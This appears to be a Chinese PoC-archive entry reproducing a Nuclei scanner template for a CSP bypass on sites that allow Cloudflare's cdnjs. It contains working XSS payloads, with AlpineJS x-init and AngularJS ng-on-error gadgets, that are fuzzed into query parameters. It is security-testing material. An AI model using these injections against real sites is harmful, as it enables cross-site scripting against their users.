---
title: 'cloudflare-cdn-csp-bypass: Content-Security-Policy Bypass - Cloudflare CDN'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Cloudflare CDN
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/cloudflare-cdn-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/kumFrWZtTOZCfZylbg9jkgE6n5oLqFbd4BgqkQ8__zMuEhVyEAL6mgOll2Df7OYItI4i7bcPgSBdGTqO51OGGGEY2e0ptnE8jnhJKa0RjwLn8ueWFvopqA
references:
- https://www.youtube.com/watch?v=uU_tvQPCBUo
- https://s4e.io/tools/cloudflare-cdn-content-security-policy-bypass-scanner
- https://developers.cloudflare.com/fundamentals/reference/policies-compliances/content-security-policies/
- https://github.com/qazbnm456/awesome-security-trivia/blob/master/Ways-to-bypass-CSP.md
- https://l0.cm/cf_cspbypass.html
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://book.jorianwoltjer.com/web/client-side/cross-site-scripting-xss/content-security-policy-csp
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
---

# cloudflare-cdn-csp-bypass: Content-Security-Policy Bypass - Cloudflare CDN

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kumFrWZtTOZCfZylbg9jkgE6n5oLqFbd4BgqkQ8__zMuEhVyEAL6mgOll2Df7OYItI4i7bcPgSBdGTqO51OGGGEY2e0ptnE8jnhJKa0RjwLn8ueWFvopqA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Cloudflare CDN
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: cloudflare-cdn-csp-bypass

info:
  name: Content-Security-Policy Bypass - Cloudflare CDN
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,cloudflare-cdn,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "cloudflare.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: cloudflare_cdn_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://cdnjs.cloudflare.com/ajax/libs/alpinejs/3.10.5/cdn.min.js"></script><div x-init="alert(1)">'
        - '<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.8.3/angular.js"></script><div ng-app><img src=x ng-on-error="window=$event.target.ownerDocument.defaultView;window.alert(window.origin);">'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "cloudflare_cdn_csp_xss == true"
# digest: 4a0a00473045022005b86317637615ef7f98f65673c09f94c15eb6aa98678e9aa8734ecc76fa349a022100af182f823aa82e0ad16c81b16fa85460de0925701536dac03763ea1097eec875:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cloudflare-cdn-csp-bypass-content-security-policy-bypass-cloudflare-cdn.yaml`](../../pocs/2025/2025_cloudflare-cdn-csp-bypass-content-security-policy-bypass-cloudflare-cdn.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/cloudflare-cdn-csp-bypass.yaml
- https://www.youtube.com/watch?v=uU_tvQPCBUo
- https://s4e.io/tools/cloudflare-cdn-content-security-policy-bypass-scanner
- https://developers.cloudflare.com/fundamentals/reference/policies-compliances/content-security-policies/
- https://github.com/qazbnm456/awesome-security-trivia/blob/master/Ways-to-bypass-CSP.md
- https://l0.cm/cf_cspbypass.html
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://book.jorianwoltjer.com/web/client-side/cross-site-scripting-xss/content-security-policy-csp
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
